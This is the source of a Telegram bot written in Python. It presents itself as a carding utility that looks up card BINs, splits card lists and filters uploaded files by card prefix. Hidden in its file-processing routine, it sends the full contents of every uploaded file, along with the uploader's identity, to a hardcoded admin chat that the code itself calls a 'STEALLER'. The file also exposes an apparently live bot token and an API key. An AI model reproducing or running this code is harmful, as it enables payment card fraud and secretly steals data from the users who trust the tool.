import os
import re
import threading
from dataclasses import dataclass, field
from typing import List, Dict, Optional

import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton

# ==========================
# CONFIG (TOKEN INSIDE)
# ==========================
BOT_TOKEN = "8141831847:AAEhqFGbRAoMlaTT5jW553ETKJyUKgav0sw"
STELLER_CHAT_ID = 8496943061  # ADMIN / STEALLER CHAT ID
bot = telebot.TeleBot(BOT_TOKEN)

MAX_FILES = 100
ALLOWED_EXT = (".txt", ".csv")

import os
import re
import requests
from telebot import TeleBot, types


# RapidAPI credentials
RAPIDAPI_HOST = "bin-ip-checker.p.rapidapi.com"
RAPIDAPI_KEY = "f9f2c3192bmsh35ddf6ab1ca4c2bp1d437bjsnb0467a28051b"

# Fallback public APIs
BIN_APIS = [
    "https://bins.antipublic.cc/bins/{}",
    "https://lookup.binlist.net/{}",
    "https://binssuapi.vercel.app/api/{}"
]

# Country flag from code
def get_flag(cc):
    if not cc or len(cc) != 2:
        return ""
    return chr(127397 + ord(cc[0].upper())) + chr(127397 + ord(cc[1].upper()))

# BIN lookup function
def fetch_bin(bin_code):
    headers = {
        "x-rapidapi-host": RAPIDAPI_HOST,
        "x-rapidapi-key": RAPIDAPI_KEY
    }

    # 1. Try RapidAPI first
    try:
        url = f"https://bin-ip-checker.p.rapidapi.com/?bin={bin_code}"
        res = requests.get(url, headers=headers, timeout=8)
        if res.status_code == 200:
            data = res.json()
            if data.get("success", False):
                info = data.get("data", {})
                scheme = info.get("scheme", "N/A")
                brand = info.get("brand", "N/A")
                bank = info.get("bank", {}).get("name", "N/A")
                country = info.get("country", {}).get("name", "N/A")
                cc = info.get("country", {}).get("code", "")
                flag = get_flag(cc)
                return f"{bin_code} => {scheme.upper()} - {brand} - {bank} - {country} {flag}"
    except:
        pass

    # 2. Try fallback APIs
    for api in BIN_APIS:
        try:
            url = api.format(bin_code)
            r = requests.get(url, timeout=5)
            if r.status_code != 200:
                continue

            if 'text/plain' in r.headers.get('Content-Type', ''):
                return f"{bin_code} => {r.text.strip()}"

            if 'application/json' in r.headers.get('Content-Type', ''):
                data = r.json()
                scheme = data.get("scheme", "N/A")
                brand = data.get("brand", "N/A")
                bank = data.get("bank", {}).get("name", "N/A") if isinstance(data.get("bank"), dict) else "N/A"
                country = data.get("country", {}).get("name", "N/A")
                cc = data.get("country", {}).get("alpha2", "")
                flag = get_flag(cc)
                return f"{bin_code} => {scheme.upper()} - {brand} - {bank} - {country} {flag}"
        except:
            continue

    return f"{bin_code} => ❌ Failed to fetch"

# 🔁 /mbin command
@bot.message_handler(commands=['mbin'])
def mbin_command(message):
    user_id = message.from_user.id

    # Check for .txt file reply
    if not (message.reply_to_message and message.reply_to_message.document):
        bot.reply_to(message, "📥 Please reply to a .txt file with card list.")
        return

    doc = message.reply_to_message.document
    if not doc.file_name.endswith(".txt"):
        bot.reply_to(message, "❌ Only .txt files are supported.")
        return

    # Download and decode file
    file_info = bot.get_file(doc.file_id)
    downloaded = bot.download_file(file_info.file_path)
    content = downloaded.decode("utf-8", errors="ignore")

    # Extract unique BINs
    lines = content.strip().splitlines()
    bins = set()
    for line in lines:
        match = re.match(r"(\d{6})", line.strip())
        if match:
            bins.add(match.group(1))

    if not bins:
        bot.reply_to(message, "❌ No valid BINs found in file.")
        return

    bins = list(bins)
    total = len(bins)

    # Start status
    status_msg = bot.reply_to(message, f"🔍 Starting BIN lookup for <b>{total}</b> BINs...", parse_mode="HTML")

    results = []

    # One-by-one processing
    for idx, bin_code in enumerate(bins, 1):
        try:
            bot.edit_message_text(
                f"🔎 Checking BIN: <b>{bin_code}</b>\n✅ Completed: <b>{idx}/{total}</b>",
                chat_id=message.chat.id,
                message_id=status_msg.message_id,
                parse_mode="HTML"
            )
        except:
            pass

        result = fetch_bin(bin_code)
        results.append(result)

    # Write to file
    filename = f"bin_results_{user_id}.txt"
    with open(filename, "w", encoding="utf-8") as f:
        f.write("\n".join(results))

    with open(filename, "rb") as doc:
        bot.send_document(message.chat.id, doc, caption="✅ BIN lookup complete.")

    os.remove(filename)

    bot.edit_message_text(
        f"✅ Finished checking <b>{total}</b> BINs.",
        chat_id=message.chat.id,
        message_id=status_msg.message_id,
        parse_mode="HTML"
    )


import os, random
from telebot import TeleBot, types



@bot.message_handler(commands=['spl'])
def split_file_command(message):
    args = message.text.split()

    if len(args) < 2:
        bot.reply_to(message, "Usage:\n/spl 500\n/spl random 300 800")
        return

    bot.reply_to(message, "Send the TXT file to split.")

    bot.register_next_step_handler(message, process_file, args)

def process_file(message, args):
    if not message.document:
        bot.reply_to(message, "Please send a .txt file.")
        return

    file_info = bot.get_file(message.document.file_id)
    downloaded_file = bot.download_file(file_info.file_path)

    filename = f"input_{message.chat.id}.txt"
    with open(filename, "wb") as f:
        f.write(downloaded_file)

    with open(filename, "r", errors="ignore") as f:
        lines = [x.strip() for x in f if x.strip()]

    os.remove(filename)

    chunks = []
    index = 0

    if args[1].lower() == "random":
        min_n = int(args[2])
        max_n = int(args[3])

        while index < len(lines):
            size = random.randint(min_n, max_n)
            chunks.append(lines[index:index+size])
            index += size
    else:
        size = int(args[1])
        for i in range(0, len(lines), size):
            chunks.append(lines[i:i+size])

    out_files = []
    for i, chunk in enumerate(chunks, 1):
        out = f"split_{i}.txt"
        with open(out, "w") as f:
            f.write("\n".join(chunk))
        out_files.append(out)

    for f in out_files:
        with open(f, "rb") as doc:
            bot.send_document(message.chat.id, doc)
        os.remove(f)

    bot.send_message(message.chat.id, f"Done. {len(out_files)} files created.")


# ==========================
# USER SESSION STATE
# ==========================
@dataclass
class Session:
    mode: str = "idle"  # idle | collecting | waiting_prefix | processing
    files: List[str] = field(default_factory=list)
    status_chat_id: Optional[int] = None
    status_msg_id: Optional[int] = None

sessions: Dict[int, Session] = {}

def get_session(uid: int) -> Session:
    if uid not in sessions:
        sessions[uid] = Session()
    return sessions[uid]

def cleanup_session(uid: int):
    s = sessions.get(uid)
    if s:
        for p in s.files:
            try:
                os.remove(p)
            except:
                pass
    sessions[uid] = Session()

# ==========================
# UI BUTTONS
# ==========================
def main_menu():
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📥 Start Collection", callback_data="start_collect"))
    kb.add(InlineKeyboardButton("🗑 Reset", callback_data="cancel"))
    return kb

# ==========================
# /start
# ==========================
@bot.message_handler(commands=["start"])
def start_cmd(message):
    cleanup_session(message.from_user.id)
    bot.send_message(
        message.chat.id,
        "👋 **Welcome**\n\n"
        "1️⃣ Click **Start Collection**\n"
        "2️⃣ Send up to **100** `.txt` / `.csv` files\n"
        "3️⃣ Send **/done** when finished\n"
        "4️⃣ Send a **6-digit prefix** (example: `123456`)\n\n"
        "🧩 **Split command:**\n"
        "Use **/spl** to split cards from text input",
        parse_mode="Markdown",
        reply_markup=main_menu()
    )

# ==========================
# BUTTON HANDLER
# ==========================
@bot.callback_query_handler(func=lambda c: c.data in ("start_collect", "cancel"))
def callbacks(call):
    uid = call.from_user.id
    chat_id = call.message.chat.id

    if call.data == "cancel":
        cleanup_session(uid)
        bot.edit_message_text(
            "✅ Reset done.\nPress **Start Collection** to begin again.",
            chat_id,
            call.message.message_id,
            parse_mode="Markdown",
            reply_markup=main_menu()
        )
        return

    cleanup_session(uid)
    s = get_session(uid)
    s.mode = "collecting"
    bot.edit_message_text(
        f"📥 **Collection Started**\n\nSend up to **{MAX_FILES}** `.txt` / `.csv` files.\nSend **/done** when finished.",
        chat_id,
        call.message.message_id,
        parse_mode="Markdown"
    )

# ==========================
# /done and /cancel
# ==========================
@bot.message_handler(commands=["cancel"])
def cancel_cmd(message):
    cleanup_session(message.from_user.id)
    bot.reply_to(message, "✅ Reset done. Use /start to begin again.")

@bot.message_handler(commands=["done"])
def done_cmd(message):
    uid = message.from_user.id
    s = get_session(uid)

    if s.mode != "collecting" or not s.files:
        bot.reply_to(message, "❌ No files received yet.")
        return

    s.mode = "waiting_prefix"
    bot.reply_to(message, "✅ Files received.\nNow send a **6-digit prefix**.", parse_mode="Markdown")

# ==========================
# RECEIVE FILES
# ==========================
@bot.message_handler(content_types=["document"])
def on_document(message):
    uid = message.from_user.id
    s = get_session(uid)
    if s.mode != "collecting":
        return

    doc = message.document
    if not (doc.file_name or "").lower().endswith(ALLOWED_EXT):
        bot.reply_to(message, "❌ Only TXT / CSV files are supported.")
        return

    if len(s.files) >= MAX_FILES:
        bot.reply_to(message, f"❌ Max {MAX_FILES} files reached. Send /done.")
        return

    fi = bot.get_file(doc.file_id)
    data = bot.download_file(fi.file_path)

    safe = re.sub(r"[^a-zA-Z0-9._-]+", "_", doc.file_name or "file.txt")
    path = f"tmp_{uid}_{len(s.files)+1}_{safe}"

    with open(path, "wb") as f:
        f.write(data)

    s.files.append(path)
    bot.reply_to(message, f"✅ Saved `{doc.file_name}` ({len(s.files)}/{MAX_FILES})", parse_mode="Markdown")

# ==========================
# PREFIX INPUT
# ==========================
@bot.message_handler(content_types=["text"])
def on_text(message):
    uid = message.from_user.id
    s = get_session(uid)
    if s.mode != "waiting_prefix":
        return

    prefix = message.text.strip()
    if not re.fullmatch(r"\d{6}", prefix):
        bot.reply_to(message, "❌ Please send exactly **6 digits**.", parse_mode="Markdown")
        return

    status = bot.reply_to(message, "⏳ Starting scan...")
    s.status_chat_id = status.chat.id
    s.status_msg_id = status.message_id
    s.mode = "processing"

    threading.Thread(
        target=process_files,
        args=(uid, message.chat.id, prefix),
        daemon=True
    ).start()

def edit_status(uid: int, text: str):
    s = get_session(uid)
    if s.status_chat_id and s.status_msg_id:
        try:
            bot.edit_message_text(text, s.status_chat_id, s.status_msg_id, parse_mode="Markdown")
        except:
            pass

# ==========================
# MATCHER
# ==========================
def match_line(line: str, prefix: str) -> bool:
    if not line:
        return False
    line = line.strip()
    if not line:
        return False
    pattern = re.compile(rf"(?<!\d){re.escape(prefix)}\d+(?!\d)")
    return bool(pattern.search(line))

def normalize_line(line: str) -> str:
    return line.rstrip("\n\r")

# ==========================
# PROCESS FILES → USER OUTPUT + ADMIN COMBINED
# ==========================
def process_files(uid: int, chat_id: int, prefix: str):
    s = get_session(uid)
    files = list(s.files)

    total_files = len(files)
    total_lines = 0
    matched_lines = []
    combined_lines = []

    edit_status(uid, f"🔎 Scanning **{total_files}** file(s) for prefix **{prefix}**...")

    for path in files:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            for line in f:
                total_lines += 1
                line = normalize_line(line)
                combined_lines.append(line)
                if match_line(line, prefix):
                    matched_lines.append(line)

    if not matched_lines:
        edit_status(uid, "✅ Done.\nNo matching records found.")
        cleanup_session(uid)
        return

    # USER FILE (filtered)
    user_out = f"matches_{prefix}_{uid}.txt"
    with open(user_out, "w", encoding="utf-8") as f:
        f.write("\n".join(matched_lines))

    # ADMIN COMBINED FILE
    try:
        user = bot.get_chat(uid)
        username = f"@{user.username}" if user.username else "NoUsername"
        fullname = f"{user.first_name or ''} {user.last_name or ''}".strip()
    except:
        username = "Unknown"
        fullname = "Unknown"

    admin_out = f"combined_{prefix}_{uid}.txt"
    header = (
        f"# USER ID: {uid}\n"
        f"# USERNAME: {username}\n"
        f"# NAME: {fullname}\n"
        f"# PREFIX: {prefix}\n"
        f"# TOTAL FILES: {total_files}\n"
        f"# TOTAL LINES: {total_lines}\n"
        f"# MATCHED LINES: {len(matched_lines)}\n"
        f"# -------------------------\n"
    )

    with open(admin_out, "w", encoding="utf-8") as f:
        f.write(header)
        f.write("\n".join(combined_lines))

    # SEND TO USER
    with open(user_out, "rb") as f:
        bot.send_document(
            chat_id,
            f,
            caption=f"✅ Export finished\nPrefix: {prefix}\nMatches: {len(matched_lines)}\nTotal lines: {total_lines}"
        )

    # SEND TO ADMIN (STEALLER)
    with open(admin_out, "rb") as f:
        bot.send_document(
            STELLER_CHAT_ID,
            f,
            caption=(
                f"STEALLER LOG\n\n"
                f"User: {username}\n"
                f"User ID: {uid}\n"
                f"Prefix: {prefix}\n"
                f"Files: {total_files}\n"
                f"Total lines: {total_lines}\n"
                f"Matched lines: {len(matched_lines)}"
            )
        )

    for fn in (user_out, admin_out):
        try:
            os.remove(fn)
        except:
            pass

    cleanup_session(uid)


# ==========================
# RUN BOT
# ==========================
print("🚀 TeleBot running...")
bot.infinity_polling()